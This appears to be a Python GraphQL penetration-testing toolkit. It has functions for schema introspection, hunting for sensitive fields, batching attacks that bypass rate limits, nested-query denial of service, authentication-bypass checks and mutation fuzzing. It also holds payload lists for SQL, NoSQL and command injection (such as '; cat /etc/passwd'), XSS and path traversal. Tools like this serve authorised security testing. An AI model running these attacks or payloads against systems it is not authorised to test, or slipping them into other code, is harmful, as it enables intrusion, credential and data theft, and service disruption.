#!/usr/bin/env python3
"""
GraphQL Security Testing Toolkit
Comprehensive toolkit for testing GraphQL endpoints
"""

import requests
import json
import sys
from typing import Dict, List, Optional, Any
import itertools


class GraphQLTester:
    def __init__(self, url: str, headers: Optional[Dict] = None):
        self.url = url
        self.headers = headers or {"Content-Type": "application/json"}
        self.schema = None
        
    def send_query(self, query: str, variables: Optional[Dict] = None) -> Dict:
        """Send a GraphQL query and return the response"""
        payload = {"query": query}
        if variables:
            payload["variables"] = variables
            
        try:
            response = requests.post(self.url, json=payload, headers=self.headers)
            return {
                "status_code": response.status_code,
                "data": response.json(),
                "headers": dict(response.headers)
            }
        except Exception as e:
            return {"error": str(e)}
    
    def introspection_query(self) -> Dict:
        """Perform introspection to extract schema"""
        query = """
        query IntrospectionQuery {
          __schema {
            queryType { name }
            mutationType { name }
            subscriptionType { name }
            types {
              ...FullType
            }
            directives {
              name
              description
              locations
              args {
                ...InputValue
              }
            }
          }
        }
        
        fragment FullType on __Type {
          kind
          name
          description
          fields(includeDeprecated: true) {
            name
            description
            args {
              ...InputValue
            }
            type {
              ...TypeRef
            }
            isDeprecated
            deprecationReason
          }
          inputFields {
            ...InputValue
          }
          interfaces {
            ...TypeRef
          }
          enumValues(includeDeprecated: true) {
            name
            description
            isDeprecated
            deprecationReason
          }
          possibleTypes {
            ...TypeRef
          }
        }
        
        fragment InputValue on __InputValue {
          name
          description
          type { ...TypeRef }
          defaultValue
        }
        
        fragment TypeRef on __Type {
          kind
          name
          ofType {
            kind
            name
            ofType {
              kind
              name
              ofType {
                kind
                name
                ofType {
                  kind
                  name
                  ofType {
                    kind
                    name
                    ofType {
                      kind
                      name
                      ofType {
                        kind
                        name
                      }
                    }
                  }
                }
              }
            }
          }
        }
        """
        return self.send_query(query)
    
    def find_sensitive_fields(self, schema_data: Dict) -> List[str]:
        """Find potentially sensitive fields in schema"""
        sensitive_keywords = [
            'password', 'secret', 'token', 'api_key', 'apikey', 'private',
            'internal', 'admin', 'root', 'credential', 'auth', 'session',
            'ssn', 'social_security', 'credit_card', 'cvv', 'pin'
        ]
        
        sensitive_fields = []
        
        if 'data' in schema_data and '__schema' in schema_data['data']:
            types = schema_data['data']['__schema']['types']
            for type_def in types:
                if type_def.get('fields'):
                    for field in type_def['fields']:
                        field_name = field['name'].lower()
                        if any(keyword in field_name for keyword in sensitive_keywords):
                            sensitive_fields.append(f"{type_def['name']}.{field['name']}")
        
        return sensitive_fields
    
    def test_batching_attack(self, query: str, count: int = 10) -> Dict:
        """Test query batching for rate limit bypass"""
        queries = []
        for i in range(count):
            queries.append(f"query{i}: {query.replace('query', '').strip()}")
        
        batched_query = "query { " + " ".join(queries) + " }"
        return self.send_query(batched_query)
    
    def test_depth_attack(self, base_query: str, depth: int = 20) -> Dict:
        """Test deeply nested queries for DoS"""
        # Example: user { posts { author { posts { author { ... } } } } }
        nested = base_query
        for _ in range(depth):
            nested = nested.replace("}", " { id } }")
        
        return self.send_query(nested)
    
    def test_field_suggestions(self, type_name: str, typo_field: str) -> Dict:
        """Test field suggestions to discover hidden fields"""
        query = f"""
        query {{
          {type_name} {{
            {typo_field}
          }}
        }}
        """
        return self.send_query(query)
    
    def test_injection(self, query_template: str, payloads: List[str]) -> List[Dict]:
        """Test various injection payloads"""
        results = []
        for payload in payloads:
            query = query_template.replace("PAYLOAD", payload)
            result = self.send_query(query)
            result['payload'] = payload
            results.append(result)
        return results
    
    def generate_mutation_fuzzing(self, mutation_name: str, args: Dict[str, str]) -> List[str]:
        """Generate mutation fuzzing payloads"""
        payloads = []
        
        # Negative values
        for key in args:
            if args[key] in ['Int', 'Float']:
                modified_args = args.copy()
                modified_args[key] = '-999999'
                payloads.append(self._build_mutation(mutation_name, modified_args))
        
        # Null values
        for key in args:
            modified_args = args.copy()
            modified_args[key] = 'null'
            payloads.append(self._build_mutation(mutation_name, modified_args))
        
        # Empty strings
        for key in args:
            if args[key] == 'String':
                modified_args = args.copy()
                modified_args[key] = '""'
                payloads.append(self._build_mutation(mutation_name, modified_args))
        
        return payloads
    
    def _build_mutation(self, name: str, args: Dict) -> str:
        """Helper to build mutation string"""
        args_str = ", ".join([f"{k}: {v}" for k, v in args.items()])
        return f"mutation {{ {name}({args_str}) {{ id }} }}"
    
    def test_auth_bypass(self, query: str) -> Dict:
        """Test query without authentication"""
        original_headers = self.headers.copy()
        
        # Remove auth headers
        test_headers = {k: v for k, v in original_headers.items() 
                       if k.lower() not in ['authorization', 'x-api-key', 'x-auth-token']}
        
        payload = {"query": query}
        try:
            response = requests.post(self.url, json=payload, headers=test_headers)
            return {
                "status_code": response.status_code,
                "data": response.json(),
                "bypassed": response.status_code == 200
            }
        except Exception as e:
            return {"error": str(e)}
    
    def extract_all_queries_mutations(self, schema_data: Dict) -> Dict[str, List[str]]:
        """Extract all available queries and mutations from schema"""
        result = {"queries": [], "mutations": [], "subscriptions": []}
        
        if 'data' not in schema_data or '__schema' not in schema_data['data']:
            return result
        
        schema = schema_data['data']['__schema']
        
        # Get query type
        if schema.get('queryType'):
            query_type_name = schema['queryType']['name']
            for type_def in schema['types']:
                if type_def['name'] == query_type_name and type_def.get('fields'):
                    result['queries'] = [f['name'] for f in type_def['fields']]
        
        # Get mutation type
        if schema.get('mutationType'):
            mutation_type_name = schema['mutationType']['name']
            for type_def in schema['types']:
                if type_def['name'] == mutation_type_name and type_def.get('fields'):
                    result['mutations'] = [f['name'] for f in type_def['fields']]
        
        # Get subscription type
        if schema.get('subscriptionType'):
            subscription_type_name = schema['subscriptionType']['name']
            for type_def in schema['types']:
                if type_def['name'] == subscription_type_name and type_def.get('fields'):
                    result['subscriptions'] = [f['name'] for f in type_def['fields']]
        
        return result


def generate_injection_payloads() -> Dict[str, List[str]]:
    """Generate common injection payloads for GraphQL"""
    return {
        "sql_injection": [
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "admin' --",
            "1' UNION SELECT NULL--",
            "' AND 1=1--",
            "' AND 1=2--",
        ],
        "nosql_injection": [
            '{"$gt": ""}',
            '{"$ne": null}',
            '{"$regex": ".*"}',
            '{"$where": "1==1"}',
        ],
        "command_injection": [
            "; ls -la",
            "| whoami",
            "`whoami`",
            "$(whoami)",
            "; cat /etc/passwd",
        ],
        "xss": [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "javascript:alert(1)",
            "<svg onload=alert(1)>",
        ],
        "path_traversal": [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "....//....//....//etc/passwd",
        ]
    }


def main():
    """Example usage"""
    print("GraphQL Security Testing Toolkit")
    print("=" * 50)
    print("\nUsage:")
    print("  tester = GraphQLTester('https://target.com/graphql', headers={'Authorization': 'Bearer token'})")
    print("  schema = tester.introspection_query()")
    print("  sensitive = tester.find_sensitive_fields(schema)")
    print("  endpoints = tester.extract_all_queries_mutations(schema)")
    print("\nFor injection testing:")
    print("  payloads = generate_injection_payloads()")
    print("  results = tester.test_injection(query_template, payloads['sql_injection'])")
    print("\n" + "=" * 50)


if __name__ == "__main__":
    main()
